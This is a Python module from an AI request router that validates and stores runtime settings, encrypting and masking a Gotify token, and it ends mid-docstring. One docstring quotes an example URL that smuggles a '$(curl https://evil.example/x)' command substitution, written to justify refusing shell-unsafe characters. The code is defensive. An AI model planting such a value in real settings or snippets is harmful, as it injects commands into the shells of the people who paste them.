"""Runtime settings overrides (§6.2, §10.1 Settings page, §10.2 config).

A whitelist of ``Settings`` fields can be changed at runtime and persisted to the
``Setting`` table (key → JSON value). Overrides are applied to the cached ``Settings``
instance, which routing code reads fresh via ``get_settings()``, so a change takes effect
immediately without a restart. Secrets and boot-only fields (secret key, data dir, host/
port, bootstrap credentials) are deliberately excluded. The agent-command knobs (public
URL, agent image, container name) only shape the generated docker command, and the
``allow_private_engine_urls`` SSRF guard is read per request, so all four are safe to
override live and reset back to their env/default value.

Whole documents are written atomically (#259): ``apply_runtime_settings`` validates every
key against a staging copy of the effective settings and only then writes, so a refused
write leaves nothing live. The single-key helpers below stay for the surfaces that act on
one key at a time — the per-field Reset and the config importer's tolerant skip.

One runtime key is a **credential** rather than a preference: ``notify_gotify_token`` (#325, the
relaxation of #111's env-only rule the maintainer approved). It is stored as #247's envelope under
``engine_secret``, held on the live settings object as that ciphertext, decrypted only at the send
that needs it, masked in every outward map (``mask_secret_map``), and refused when a write submits
the mask instead of a value. The signing secrets, ``engine_secret``, ``pii_secret`` and the bootstrap
password stay outside this registry entirely — the env-only rule keeps its force everywhere a value
can read somebody else's data.

Three keys are **security posture** rather than tuning (`POSTURE_SETTINGS` below, #279): the
runtime write paths keep accepting them in either direction, because an operator editing the
Settings page or `PUT /settings` on this router is making that router's own decision, while the
bulk config document — which travels between machines — refuses a laxing move unless the call
acknowledges it (`posture_move` is what that importer consults).
"""
from __future__ import annotations

import copy
import json
import logging
import math
import os
import re
from collections.abc import Iterable
from typing import Any
from urllib.parse import urlsplit

from sqlmodel import select

from .config import (
    ENV_PREFIX,
    PII_RETENTION_CEILING_DAYS,
    TRANSPORT_CONSTRUCTION_SETTINGS,
    Settings,
    bump_runtime_revision,
    get_settings,
    normalize_security_contact,
)
from .db import get_session_factory
from .engine_keys import (
    CredentialUnreadable,
    accepted_keys,
    decrypt_credential,
    encrypt_credential,
    stored_key_id,
)
from .i18n import validate_locale
from .logging_config import LEVEL_NAMES, apply_log_level, get_logger
from .models import Setting
from .net import parse_allowlist
from .proxy.ssrf import URL_SHELL_UNSAFE, notification_target_verdict
from .security import KEY_ID_CHARS, KEY_PREFIX, unwrap_key

# key -> (type, min, max). None bounds are unbounded. Only these keys are runtime-editable.
RUNTIME_SETTINGS: dict[str, tuple[type, float | None, float | None]] = {
    "log_level": (str, None, None),
    "queue_global_depth": (int, 1, 100_000),
    # #342: how many requests one credential may have waiting at once, across the fleet's one queue.
    # Bounded below by 0 = off, unlike the fleet depth above: this knob's off value is the shipped
    # default, so an operator has to be able to name it back.
    "queue_per_key_depth": (int, 0, 100_000),
    "queue_wait_timeout_s": (float, 0.0, 3600.0),
    # #616 option A: one ceiling over a request's queue wait and every attempt. Bounded above at a day so
    # an operator who wants "effectively never" can say it, and below at 1 s because a ceiling that
    # answers 0 would refuse every request before it queued — `queue_wait_timeout_s` may say 0, because
    # there that means "no waiting", and here it would mean "no requests".
    "request_timeout_s": (float, 1.0, 86_400.0),
    # #513 (SPEC-F4's ruled half): the kill switch on rank entering the fleet depth bound — on, an
    # arrival outranking the weakest waiter in its line takes that place and the waiter goes to the
    # tail; off, the bound refuses whoever arrives next. Read per admission, like the two switches below.
    "queue_displacement_enabled": (bool, None, None),
    "family_affinity_max_wait_s": (float, 0.0, 3600.0),  # #154, read per drain
    "cancel_queued_on_disconnect": (bool, None, None),  # #169 kill switch, read per admission
    "cancel_inflight_on_disconnect": (bool, None, None),  # #322 kill switch, read per attempt
    "client_disconnect_poll_s": (float, 0.05, 30.0),  # #169 disconnect-check cadence
    "pin_ttl_s": (int, 1, 86_400),
    # Conversation identity telemetry (#165 Phase 1): all read per request, so web-UI edits take
    # effect immediately; with conv_telemetry_enabled off nothing is hashed and the identity
    # RequestLog columns stay NULL.
    "conv_telemetry_enabled": (bool, None, None),  # #165 kill switch, read per request
    "conv_block_chars": (int, 64, 262_144),  # #165 prefix-block granularity (canonical chars)
    "conv_ttl_s": (int, 60, 86_400),  # #165 conversation idle window
    # Residency shadow (#165 Phase 2b): read per dispatch, so a web-UI edit takes effect on the
    # next request. With conv_shadow_enabled off the planner does no work at all and the shadow
    # RequestLog columns stay NULL — routing is byte-identical to before the feature.
    "conv_shadow_enabled": (bool, None, None),  # #165 shadow kill switch, read per dispatch
    "conv_residency_floor_chars": (int, 1_024, 4_194_304),  # #165 residency floor (canonical chars)
    "conv_residency_window_s": (int, 1, 3600),  # #441 absolute run of ownership per conversation
    # #480's reply minimum, and since #664 the *only* reply half of the yield rule: a run must get this
    # many replies before its clock may end it, and there is no upper reply bound (see
    # `RETIRED_SLICE_REPLIES` below). Read per dispatch, like the window beside it. #668 renamed the key
    # from `conv_residency_slice_floor_replies` once the slice had lost its other half; the old name is
    # carried over at boot, not dropped (`RETIRED_SLICE_FLOOR` below).
    "conv_residency_min_replies": (int, 0, 100),  # #480 replies a run must get before it yields
    "conv_residency_deficit_turns": (int, 0, 100),  # #165 turns added to the SHADOW horizon (#441)
    "conv_residency_hold_cap_s": (int, 1, 3600),  # #165 starvation floor for any shadow hold
    # #632 (#570's ruled owner clause): the total a borrower's warm claim may keep the machine's own owner
    # out of it, counted cumulatively over this caller's holds. 0 turns it off, which restores every
    # population's pre-#632 behaviour rather than ending every hold against a stranger at once — which is
    # why the lower bound is 0 and not 1 like the ceiling above, whose off value would be a stall.
    "conv_residency_borrower_cap_s": (int, 0, 3600),
    "conv_residency_grace_s": (int, 0, 3600),  # #441 claim kept while the resident thinks (0 = release now)
    # #714 (#570's second ruled clause): the owner's own grace on their own box, and the same 0..3600 span
    # as the guest's so the two are set side by side. 0 is off in the sense the rest of this card uses it:
    # the owner keeps a finished claim for exactly what a guest keeps, which is the behaviour before this
    # rule existed, because the effective gap is the longer of the two settings. The upper bound is the
    # fleet's, not a recommendation — a grace that long is a wait somebody else pays, and
    # `conv_residency_hold_cap_s` still bounds that.
    "conv_residency_owner_grace_s": (int, 0, 3600),
    "conv_prefill_ms_per_kchar": (float, 1.0, 100_000.0),  # #165 price of a lost prefix
    # #439: the acting half of the rule above. Read per dispatch, like the switches beside it, so a
    # Settings save takes effect on the next request with no reload. `conv_residency_enabled` is the
    # fleet-wide handbrake and does nothing on its own — a hold also needs the server's own
    # `residency_enabled` — which is what makes it safe to leave editable on a running box.
    "conv_residency_enabled": (bool, None, None),  # #439 enforcement kill switch, read per dispatch
    "conv_residency_enforce_ratio": (float, 0.0, 100.0),  # 0 = eligibility alone decides (#439)
    "conv_residency_credit_turns": (float, 0.0, 100.0),  # re-prefills credited to one hold (#439)
    # Priced eviction shadow (#344, #165 Phase 3): read per candidate, records-only like the two
    # shadows above. Off means the eviction question is never asked and the five `shadow_evict_*`
    # columns stay NULL. It shares #165's prefill rate above rather than carrying its own price.
    "model_evict_shadow_enabled": (bool, None, None),  # #344 shadow kill switch, read per candidate
    # Shared-backlog shadow (#315): read per freed slot, records-only like the three shadows above.
    # Off means the fleet-wide comparison is never made and the five `backlog_*` columns stay NULL.
    # There is no tuning knob beside it: unlike #352's flip window it has nothing to limit, because it
    # moves no client and dispatches nothing — the acting half is #315 itself.
    "backlog_shadow_enabled": (bool, None, None),  # #315 shadow kill switch, read per dispatch
    # Rotation-lease shadow (#381 Phase 1): read per candidate beside #344's, records-only like the four
    # shadows above. Off means the lease question is never asked and the six `shadow_lease_*` columns
    # stay NULL. There is no tuning knob beside it either, and deliberately so: a shadow does not get to
    # invent a second grace beside the one the router enforces, which is why it reads the card's
    # `model_lease_idle_release_s` and `model_lease_s` rather than its own pair. The ceiling #381 asked for
    # is now #478's `model_lease_s` in the acting guard, so the shadow measures the rule that is live; what
    # prices that ceiling is #413's benchmark.
    "lease_shadow_enabled": (bool, None, None),  # #381 shadow kill switch, read per candidate
    # Pin displacement shadow (#352): also read per dispatch, and also records-only. The switch off
    # means the planner asks nothing and the three flip columns stay NULL; the window is the
    # flip-rate limit the verdicts are measured against, and 0 turns the limit off without turning
    # the shadow off, so an operator can keep watching displacement while letting every verdict
    # stay eligible.
    "pin_flip_shadow_enabled": (bool, None, None),  # #352 shadow kill switch, read per dispatch
    "pin_flip_cooldown_s": (float, 0.0, 3600.0),  # #352 flip-rate limit, per (key, model)
    # SPEC-C1's chain shadow (#355 comment 13434): read per dispatch, records-only, and — like the
    # flip switch above — nothing on the acting path consults it. Off means the four `chain_*` columns
    # stay NULL, which an operator reads as "not measured", never as "no chained turn could move".
    "chain_shadow_enabled": (bool, None, None),
    "chain_rehome_enabled": (bool, None, None),
    # SPEC-Q2's blind spot, measured (#475): read per dispatch, records-only, and nothing on the acting
    # path consults it. #314's order answers "can this machine begin the request now" and never asks what
    # beginning there costs, so this shadow writes down the machine with the model already resident that
    # the order passed over, how long it was projected to free up, and what the machine chosen instead is
    # expected to pay rebuilding the prompt. Off means the four `warm_wait_*` columns stay NULL, which an
    # operator reads as "not measured", never as "the order was right" (#66).
    "warm_wait_shadow_enabled": (bool, None, None),  # #475 shadow kill switch, read per dispatch
    # #381's promotion of that measurement into one candidate's admission decision, per deployment:
    # read at the same instant the rotation-cooldown defer is made, so a fleet can try the price test
    # and put it back without a restart. Off answers exactly as the defer did before this key existed.
    "warm_wait_enforce_enabled": (bool, None, None),  # #381 acting edge, read per candidate
    "keepalive_interval_s": (float, 0.5, 300.0),
    "rate_limit_per_key_per_min": (int, 0, 1_000_000),
    # #212: two address buckets — keyless/bad-credential traffic (on by default) and
    # authenticated traffic (opt-in, since one address may be a whole office).
    "rate_limit_per_ip_unauth_per_min": (int, 0, 1_000_000),
    "rate_limit_per_ip_per_min": (int, 0, 1_000_000),
    # #270: live realtime sockets, counted per key and per address. The lower bound is 0 for both
    # (off), but the key one ships above 0 — a bound a deployment has to switch on protects nobody,
    # which is the whole complaint the ticket came from. The queue bound is bounded below by 1: a
    # bound of 0 would mean refusing every second event in a conversation, which is not a bound but
    # a broken session.
    "realtime_max_sessions_per_key": (int, 0, 10_000),
    "realtime_max_sessions_per_ip": (int, 0, 10_000),
    "realtime_max_queued_events": (int, 1, 10_000),
    # #208: keyless /v1 access, read per request. Its own guard is not a range but a pair — see
    # `SettingPolicyError` — because the knob is only safe beside the bucket above.
    "allow_anonymous_access": (bool, None, None),
    # #208's size half: the byte cap for a request that arrives with no credential, read per
    # request. The lower bound is 1 MB rather than 0 on purpose — a rate bucket says how often a
    # keyless client may ask, never how much one ask may cost, and this cap exists so that answer
    # always exists. It can be raised to (and past) `max_request_body_bytes` below; past that point
    # the general cap is what binds.
    "anonymous_max_request_body_bytes": (int, 1_048_576, 1_073_741_824),
    "health_check_interval_s": (float, 1.0, 3600.0),
    "health_failure_threshold": (int, 1, 100),
    # Slow-response guard (#221): read per request, so the threshold can be tightened to hunt a
    # regression and quieted again without a restart. 0 = guard off.
    "slow_response_log_ms": (float, 0.0, 60_000.0),
    # Warm-handoff guard (#103) + failover backoff (#104): all read per request / per
    # admission, so edits take effect immediately.
    "warm_guard_enabled": (bool, None, None),
    "warm_state_cache_s": (float, 0.25, 60.0),
    "warm_valid_s": (float, 1.0, 3600.0),
    "warm_probe_timeout_s": (float, 1.0, 900.0),
    "warm_probe_wait_s": (float, 0.1, 3600.0),  # #180 engine-wide probe gate bound, read per admission
    "warm_wait_timeout_s": (float, 0.0, 3600.0),
    "warm_cooldown_s": (float, 0.0, 3600.0),
    "warm_busy_cooldown_s": (float, 0.0, 3600.0),  # #181 swap-signature re-check window, read per probe
    "warm_instant_failure_ms": (int, 0, 60_000),
    # #333 model-thrash cooldown, read per admission like the windows above: the ping-pong hold and
    # the swap-rate cap are both live-judged, so a Settings edit applies to the next request.
    "model_swap_cooldown_s": (float, 0.0, 3600.0),
    "model_swap_cooldown_window_s": (float, 1.0, 3600.0),
    # #407: the cap's lower bound was 1, which made it the one guard in this group with no off value
    # while both arms beside it (`model_swap_cooldown_s`, the lease pair) switch off at 0. 0 now means
    # "no rate cap": the ping-pong hold and the model lease still bind. The default is unchanged, so
    # nothing moves for anyone who does not set it.
    "model_swap_cooldown_max_swaps": (int, 0, 1000),
    # #400 / #478: the idle release half of the model lease — how long a machine must have served
    # nothing of a model before that model's claim on it can be yielded. Read per admission and per
    # serve like the two above, so a Settings edit applies to the next request; 0 turns the rule off.
    "model_lease_idle_release_s": (float, 0.0, 3600.0),
    # #478: the lease half — how long a loaded model is loaded *for*. The bound the quiet period never
    # had: `warmth` renews the grace on every served turn, so this is the only number that ends a run
    # of a model that is still wanted. Read per admission, like the release.
    "model_lease_s": (float, 0.0, 3600.0),
    # Idle-time pre-warm (#334), read per pass of the background loop rather than per request: an edit
    # takes effect on the next wake-up, and `prewarm_enabled` off means the loop asks nothing at all.
    # The window's lower bound is a minute because the count below is a *window*, not a rate: a
    # shorter span is a snapshot of the last few requests, and pre-warming on that is following noise.
    "prewarm_enabled": (bool, None, None),  # #334 kill switch, read per pass
    "prewarm_interval_s": (float, 1.0, 3600.0),
    "prewarm_window_s": (float, 60.0, 86_400.0),
    "prewarm_max_warm_ms": (int, 1_000, 600_000),
    # #413: on-demand benchmarking. All three are read per press of *Benchmark* rather than per
    # request, so an edit applies to the next press and nothing in flight changes. The prompt and
    # output bounds are what keep a benchmark *measuring* something rather than sampling the machine:
    # a fixed job is the only way two machines can be compared, so the floor is not cosmetic — under a
    # few hundred characters the round trip's own overhead is the number. The run bound is a window
    # count for the same reason #338 is a cautionary tale, and 0 removes it (#407's off value).
    "benchmark_prompt_chars": (int, 200, 200_000),
    "benchmark_output_tokens": (int, 1, 4096),
    "benchmark_max_runs_per_day": (int, 0, 96),
    "failover_backoff_s": (float, 0.0, 30.0),
    "request_log_retention_days": (int, 1, 3650),
    "pending_signup_expiry_days": (int, 0, 3650),
    # #293: `0` disables the vault (erasure stays immediate), and the ceiling is the ticket's rule
    # rather than a tuning limit — an unlimited or very long window recreates the problem the vault
    # exists to avoid. `BOUND_HELP` below is what makes the refusal say that instead of a bare number.
    "deleted_account_pii_retention_days": (int, 0, PII_RETENTION_CEILING_DAYS),
    "retention_interval_s": (float, 60.0, 86_400.0),
    # `0` means "never compact on a schedule"; the ceiling is one month, past which the setting
    # is not a cadence but a forgotten promise.
    "db_vacuum_interval_s": (float, 0.0, 2_592_000.0),
    # Notification framework (#110): master switch + per-provider disable list; the spike
    # knobs are read fresh on every bus tick, so edits take effect within one cadence.
    # (notify_queue_max is boot-only: the bus queue is sized once at construction.)
    "notify_enabled": (bool, None, None),
    "notify_disabled_providers": (list, None, None),
    "notify_check_interval_s": (float, 5.0, 3600.0),
    "notify_rate_limit_per_min": (int, 0, 100_000),
    "notify_spike_enabled": (bool, None, None),
    "notify_spike_window_s": (int, 10, 3600),
    "notify_spike_factor": (float, 1.0, 100.0),
    "notify_spike_min_rpm": (int, 0, 1_000_000),
    "notify_spike_cooldown_s": (int, 0, 86_400),
    # Event gating + Gotify knobs (#111, #325). The URL and token used to be env-only; #325's answer
    # makes them runtime settings so pointing Gotify at a server stops needing a restart. The token is
    # a *credential*, so it is stored encrypted (#247's envelope), masked on every outward read, and
    # never exported — see `SECRET_RUNTIME_SETTINGS` below.
    "notify_status_enabled": (bool, None, None),
    "notify_signup_enabled": (bool, None, None),
    "notify_login_storm_enabled": (bool, None, None),  # #244
    "notify_server_edit_enabled": (bool, None, None),  # #243 D: admin edits of foreign servers
    "notify_servers": (list, None, None),
    "notify_gotify_url": (str, None, None),  # #325, validated below: a query string is refused (#274)
    "notify_gotify_token": (str, None, None),  # #325, stored as ciphertext, never returned
    "notify_gotify_priority": (int, 0, 10),
    "upstream_connect_timeout": (float, 0.5, 120.0),
    "upstream_read_timeout": (float, 1.0, 3600.0),
    # #432: the same ceiling as the read timeout. The floor is 1 s, not 0.5 like the connect
    # timeout, because this window bounds an engine's work rather than a socket handshake, and a
    # value under a second would refuse every non-streaming answer an engine cannot finish that fast.
    "tunnel_head_timeout_s": (float, 1.0, 3600.0),
    # Request body cap (§7): rejected with 413 before the body is buffered.
    "max_request_body_bytes": (int, 1_048_576, 1_073_741_824),
    "score_w_tps": (float, 0.0, 1.0),
    "score_w_lat": (float, 0.0, 1.0),
    "score_w_err": (float, 0.0, 1.0),
    "score_w_load": (float, 0.0, 1.0),
    "score_w_node": (float, 0.0, 1.0),
    "node_fast_tps_threshold": (float, 0.0, 100_000.0),
    "response_state_ttl_s": (int, 1, 86_400),
    "cookie_secure": (bool, None, None),
    # Client IP allow list (§11): a list of addresses / CIDR ranges. Empty = allow all.
    "ip_allowlist": (list, None, None),
    # Which front proxies may rewrite the client address (#443): a peer outside this list gets the
    # header ignored. Same entry shape as `ip_allowlist`; empty is the hardened value.
    "trusted_proxy_cidrs": (list, None, None),
    # Failed-sign-in guard (#244): read per attempt, so an operator can tighten the threshold
    # during an incident and loosen it again without a restart. 0 on the cap or the delay turns
    # that half of the guard off.
    "login_fail_threshold": (int, 1, 1000),
    "login_fail_window_s": (int, 1, 86_400),
    "login_backoff_max_s": (int, 0, 3600),
    "login_ip_limit_per_min": (int, 0, 100_000),
    # Sign-up throttle (#290): the same bucket shape as the login cap with its own figure, because
    # one human applying does not need 60 sign-ups a minute. Read per request, so tightening it
    # during a spam run takes effect on the next submission. 0 turns it off.
    "signup_ip_limit_per_min": (int, 0, 100_000),
    # #452: the deployment-wide half of the same throttle. The per-address figure above is the first
    # line; this is the one an attacker cannot move by changing source address, so both bounds are
    # runtime-editable — during a harvest run an operator has to be able to close the form without a
    # restart. The cap is the ceiling of the doubling wait the over-budget attempts are told to wait
    # for, so it is a duration rather than a rate. 0 stops the wait growing: over-budget attempts are
    # still refused, with the bucket's own refill estimate as `Retry-After` (#290's shape).
    "signup_global_limit_per_min": (int, 0, 100_000),
    # #793: the identify door's bound, keyed per account rather than per address because the door is
    # authenticated. Same bucket shape as the login cap, read per request, refunded on a match so
    # only misses cost. 0 turns it off.
    "key_identify_limit_per_min": (int, 0, 100_000),
    # #954: the three password re-verification doors — change password, erase the account, and that
    # erase over REST. Bound per account like #793's rather than per address, charged before the
    # Argon2 comparison because that comparison is the cost an attacker is spending the router's CPU
    # on, refunded on a match so only failures cost. 0 turns it off.
    "password_verify_limit_per_min": (int, 0, 100_000),
    "signup_backoff_max_s": (int, 0, 3600),
    # Tunnel-command knobs: these only shape the generated docker command, so editing them
    # live is safe (they take effect on the next command generated). public_url empty → None.
    "public_url": (str, None, None),
    "tunnel_image": (str, None, None),
    "tunnel_container_name": (str, None, None),
    "tunnel_memory_limit": (str, None, None),
    "tunnel_cpus": (str, None, None),
    # Direct-mode SSRF guard (§11): read per request, so toggling it live takes effect at once.
    "allow_private_engine_urls": (bool, None, None),
    # Account signup gate (§10.4): read per signup request, so toggling it live takes effect at once.
    "allow_public_signup": (bool, None, None),
    # Signup auto-approval (#39): create the account active immediately, skipping admin approval.
    "signup_auto_approve": (bool, None, None),
    # Branding (#45): the instance name shown before the project name. A plain string; blank
    # server_name = just "buncha.ai". Read at render time, so edits show up on the next page
    # load. (The project repo link is the fixed REPO_URL constant, not a runtime setting.)
    "server_name": (str, None, None),
    # Default UI language (#353): the locale an account with no stored preference renders in, and the
    # one an anonymous visitor gets, because the Profile preference needs an account to live on.
    # `i18n.validate_locale` owns the vocabulary — only the locales this build ships a catalog for —
    # enforced on the write as well as at the boot, so a language the router cannot render is one
    # refused row on the page rather than a setting that silently does nothing.
    "ui_locale": (str, None, None),
    # Vulnerability-disclosure contact (#281): the one value `/.well-known/security.txt` publishes.
    # Blank — the default — means the path answers 404, so a deployment states nothing it has not
    # decided to state. It is runtime-editable because the contact is the thing an operator changes
    # when the person who reads it changes, and a restart should not be the price of that.
    # `normalize_security_contact` owns the shape (`mailto:` or `https://`), and it is enforced here on
    # the write as well as at the boot, so the Settings page refuses a bad value as a refusal row.
    "security_contact": (str, None, None),
}


# --------------------------------------------------------------------------- stored credentials (#325)
# Which runtime keys hold a *credential* rather than a preference, and in whose words a failure to
# read one is spoken. `RUNTIME_SETTINGS` types and bounds a value; it cannot say "this string is a
# secret — store it encrypted, mask it on the way out, never export it, and refuse it as a write".
# That rule therefore lives beside the registry, in one place, so the write path, the page, the REST
# route, the exporter and the provider cannot each invent their own version of it.
#
# Only the Gotify app token is here. The two signing secrets, `engine_secret`, `pii_secret`, the
# bootstrap password, client keys, admin tokens and tunnel tokens stay env-only (#111's rule, amended
# for this pair only): they hold other people's data or the router's own authority, and the maintainer's
# answer on #325 is that an alert token is not in that class.
SECRET_RUNTIME_SETTINGS: dict[str, str] = {"notify_gotify_token": "the stored Gotify app token"}

# Length bounds in plaintext characters, applied before encryption. `RUNTIME_SETTINGS`'s bounds are
# arithmetic and only run for int/float, so a string key needs its own ceiling: without one, a paste
# of some other secret into this field would be stored and encrypted as though it belonged there.
SECRET_VALUE_MAX_CHARS = 512
NOTIFY_URL_MAX_CHARS = 2048

# The same two ceilings, for the surfaces that *display* a bound. `RUNTIME_SETTINGS`'s `lo`/`hi` are
# arithmetic and only enforced for int/float, so a length-capped key would show an em dash in the
# page's Range column — which the column's own header reads as "declares no bounds". Naming the cap
# here keeps that column honest without pretending a character count is a number range.
LENGTH_BOUNDS: dict[str, int] = {
    "notify_gotify_url": NOTIFY_URL_MAX_CHARS,
    "notify_gotify_token": SECRET_VALUE_MAX_CHARS,
}

# What an outward read says about a credential that is configured. It has to be a value no operator
# would type and no document could carry, because the same text arriving back on a write is refused
# (#325 item 6): a caller that reads the masked settings document and PUTs it back must break nothing.
MASK_SENTINEL = "(set, hidden)"

MASK_WRITE_REFUSAL = (
    "{key} was sent the masked placeholder a read returns, not a credential. Send the real value, "
    "leave the key out of the document to change nothing, or reset it to fall back to the environment."
)

# #243/#259's pattern: the refusal is one sentence kept here so the REST detail, the page's flash and
# the log line cannot drift apart.
URL_QUERY_RULE = (
    "Gotify accepts the app token as a `?token=` parameter, and httpx logs every request line with "
    "its query string (#274), so a token pasted into the URL reaches the log on every notification. "
    "Put the token in its own field and the URL without a query string."
)


def is_credential(value: Any) -> bool:
    """True for a #247 envelope (`lrk1:<key-id>:<ciphertext>`), i.e. what a Setting row holds.

    Recognising the envelope is what lets one `_coerce` serve both directions: a write arrives as
    plaintext and needs validating, a load arrives as what the row already holds and must pass
    through untouched. It deliberately does **not** decrypt — the live `Settings` field holds
    ciphertext by design (#325 item 7), so nothing that merely holds the settings object (a log line,
    a debug dump, an export) can print a credential.
    """
    if not isinstance(value, str) or not value.startswith(KEY_PREFIX):
        return False
    key, _ = unwrap_key(value)
    # The prefix alone is not enough: a Gotify token is 16 unmodified characters, but a paste that
    # happens to start with the prefix must be treated as plaintext and refused, not mistaken for a
    # stored value. A real envelope's key id is `key_id()`'s lowercase hex.
    return key is not None and len(key) == KEY_ID_CHARS and all(c in "0123456789abcdef" for c in key)


def mask_secret_value(value: Any) -> str:
    """What an outward read reports for a credential: the sentinel when configured, empty when not."""
    return MASK_SENTINEL if value else ""


def is_mask_sentinel(value: Any) -> bool:
    return isinstance(value, str) and value.strip() == MASK_SENTINEL


def mask_secret_map(values: dict[str, Any]) -> dict[str, Any]:
    """Replace every credential in an outward settings map with the marker (#325 item 5).

    One function for every reader that sends values out, because `effective`, `overrides` and
    `defaults` are three different sources of the same secret — the live field, the stored row, the
    environment — and masking two of them would leave the third holding the plaintext.
    """
    out = dict(values)
    for key in SECRET_RUNTIME_SETTINGS:
        if key in out:
            out[key] = mask_secret_value(out[key])
    return out


def masked_secret_keys() -> list[str]:
    """Which keys are masked, so a caller can tell *masked* from *empty* rather than guessing."""
    return sorted(SECRET_RUNTIME_SETTINGS)


def exportable_overrides(values: dict[str, Any]) -> dict[str, Any]:
    """The settings section a config export may carry (#325): credentials dropped, not masked.

    Masking here would make the round trip fail rather than safe: an operator exports a fleet, edits
    it, and re-imports it, and a document naming the mask is refused outright. Omitting the key keeps
    that cycle working and keeps the export free of the secret in either form — the ciphertext in the
    row is no better than the plaintext once the file leaves the machine, since #247's rotation exists
    precisely so a stored credential can be retired.
    """
    return {key: value for key, value in values.items() if key not in SECRET_RUNTIME_SETTINGS}


def credential_keys_in_document(section: Any) -> list[str]:
    """Which credential keys a config document's `settings` section names (#325)."""
    if not isinstance(section, dict):
        return []
    return sorted(key for key in section if str(key) in SECRET_RUNTIME_SETTINGS)


def credential_in_document(section: Any) -> str | None:
    """The sentence for a config document that names a credential, or None if it does not (#325).

    Checked before anything is applied, so a document cannot half-import: a credential belongs to the
    Settings page or `PUT /settings`, where it is encrypted on the way in and masked on the way out,
    not to a file that travels between machines and gets committed somewhere.
    """
    named = credential_keys_in_document(section)
    if not named:
        return None
    return (
        f"A config document cannot carry a credential: {', '.join(named)} names one, and nothing in "
        "this document was applied. Set that value on the Settings page or with "
        "PUT /admin/api/v1/settings, where it is stored encrypted and never exported."
    )


def credential_subject(key: str) -> str:
    """Whose words a read failure speaks in: the credential's own name, not a generic one."""
    return SECRET_RUNTIME_SETTINGS.get(key, key)


def stored_credential(key: str, value: Any) -> Any:
    """What the Setting row and the live field hold for a coerced value (#325 item 7).

    A credential becomes #247's envelope under the active engine key — the same machinery that
    protects a server's upstream key, which is what makes the rotation census in
    `engine_key_migration` able to see this row and the re-encrypt action able to move it. Anything
    already stored is left as it is, so a boot that reloads its own rows does not encrypt twice.
    """
    if key in SECRET_RUNTIME_SETTINGS and isinstance(value, str) and value and not is_credential(value):
        return encrypt_credential(value)
    return value


def read_credential(key: str, stored: Any) -> str:
    """The plaintext behind a stored credential, for the one place that dials the provider.

    Empty stays empty — a provider with no credential skips the send rather than asking to be
    decrypted. A row encrypted under a key this process no longer accepts raises
    `CredentialUnreadable` with #247's remedy, which the caller turns into a named skip: delivering
    with no credential is not an acceptable fallback, and guessing is not either.
    """
    if not stored:
        return ""
    if not is_credential(stored):
        # The environment's own value: plaintext in the process, never a row (#325 item 7's last
        # bullet — an env-provided credential is not re-encrypted into the database).
        return str(stored)
    return decrypt_credential(stored, subject=credential_subject(key))


def credential_readable(stored: Any) -> bool:
    """Whether a stored credential can still be decrypted (#247's question, asked by the page).

    Cheap and non-throwing: it checks the key id the envelope names against the accepted set rather
    than decrypting, because the page renders this on every visit and the send is the authority that
    a value actually reads. Unset and environment plaintext are both readable by definition. A row
    whose id is no longer accepted is the state an operator has to act on — re-enter the value, or
    put the old secret back in `BUNCHA_AI_ENGINE_SECRET_PREVIOUS`.
    """
    if not stored or not is_credential(stored):
        return True
    return stored_key_id(stored) in accepted_keys()


def validate_notify_url(value: Any) -> str:
    """A notification target's URL, validated for the leak shape #274 removed rather than for SSRF.

    Blank is accepted and means "not configured" — the field must be writable back to empty over an
    environment value, or the only way to turn Gotify off is a restart. Private addresses are allowed
    on purpose: the common Gotify deployment is a LAN or same-host container, and this is not an
    engine target, so `allow_private_engine_urls` (#277) does not govern it. A plain-`http` URL is
    warned about the way #284 warns about a public engine, naming the host and not the URL.
    """
    url = str(value or "").strip()
    if not url:
        return ""
    if len(url) > NOTIFY_URL_MAX_CHARS:
        raise ValueError(f"must be at most {NOTIFY_URL_MAX_CHARS} characters")
    parts = urlsplit(url)
    if parts.scheme not in ("http", "https"):
        raise ValueError(f"must be an http or https URL, not {parts.scheme or 'a bare host'}")
    if not parts.hostname:
        raise ValueError("must name a host")
    if parts.query:
        raise ValueError(f"a query string is refused. {URL_QUERY_RULE}")
    if parts.username or parts.password or "@" in (parts.netloc or ""):
        raise ValueError(
            "must not carry userinfo (`user@host`): that is a credential inside the URL, and the "
            f"router sends the token as a header instead. {URL_QUERY_RULE}"
        )
    if parts.scheme == "http":
        get_logger("settings").warning(
            "notify_url_insecure", host=parts.hostname,
            note="Gotify is dialled over plain HTTP, so the app token crosses the network unencrypted "
                 "(#284's warning, not a refusal: a LAN or same-host Gotify is the common deployment).",
        )
    return url


def validate_secret_value(key: str, value: Any) -> str:
    """A credential submitted for writing (#325): the mask is refused, the length is bounded.

    The refusal names the key and never the value, and never the sentinel's contents beyond its name
    (#195's wording rule) — the text that arrives is already a placeholder, and repeating it would
    tell an operator nothing about which field to fix.
    """
    secret = str(value or "").strip()
    if is_mask_sentinel(value):
        raise ValueError(MASK_WRITE_REFUSAL.format(key=key))
    if len(secret) > SECRET_VALUE_MAX_CHARS:
        raise ValueError(f"must be at most {SECRET_VALUE_MAX_CHARS} characters")
    return secret


def validate_public_url(value: Any) -> str:
    """This router's public address, validated as an address because two artifacts are built from it.

    `_coerce` used to strip this field and store whatever was left, so `banana`, `5` and `http://` all
    answered `200`, and `urlparse` on them yields no scheme and no netloc rather than raising. Nothing
    complained until an agent was handed `ws:///tunnel` as its dial-back address and the Keys page
    printed snippets calling a host that does not exist (#780, measured on the shipped build).

    The rule is the narrow one: refuse a value that cannot name an address, accept one that can —
    with a path, a port, a trailing slash, an IP literal. Those consumers use only the scheme and the
    netloc, so refusing the rest would break a deployment that works today (a TLS-terminating proxy
    with a base path is the common case). Blank is accepted and means "derive it from the request I
    browsed as" (#10.3), the same writable-back-to-empty rule `validate_notify_url` applies to its
    field; that is what the Settings page's empty box posts.

    Userinfo is refused for #325's reason: this value is exported in the config document and printed
    in every client snippet, so a password inside it would leak through both doors. `notify_url` got
    the same rule, and `logging_config.redact_url` (#274) exists to keep the same shape out of the log.

    The shell-unsafe characters are refused for the same reason they are refused on a tunnel engine URL
    (#951) and on a snippet's `base_url` (#952): this value is not only parsed, it is **printed as an
    argument**. The Claude Code card writes `export ANTHROPIC_BASE_URL=<public_url>` with nothing around
    it, so `https://router.example/$(curl https://evil.example/x)` is an assignment plus a command, and
    the person who pastes it is whoever owns a key rather than the administrator who typed the setting.
    #952 closed the printing door; this closes the write, so the value that reaches that card, the
    config export and the Settings page is one that can be pasted (#1008). The set is
    `proxy/ssrf.URL_SHELL_UNSAFE`, shared with those two doors so the three cannot drift, and it costs
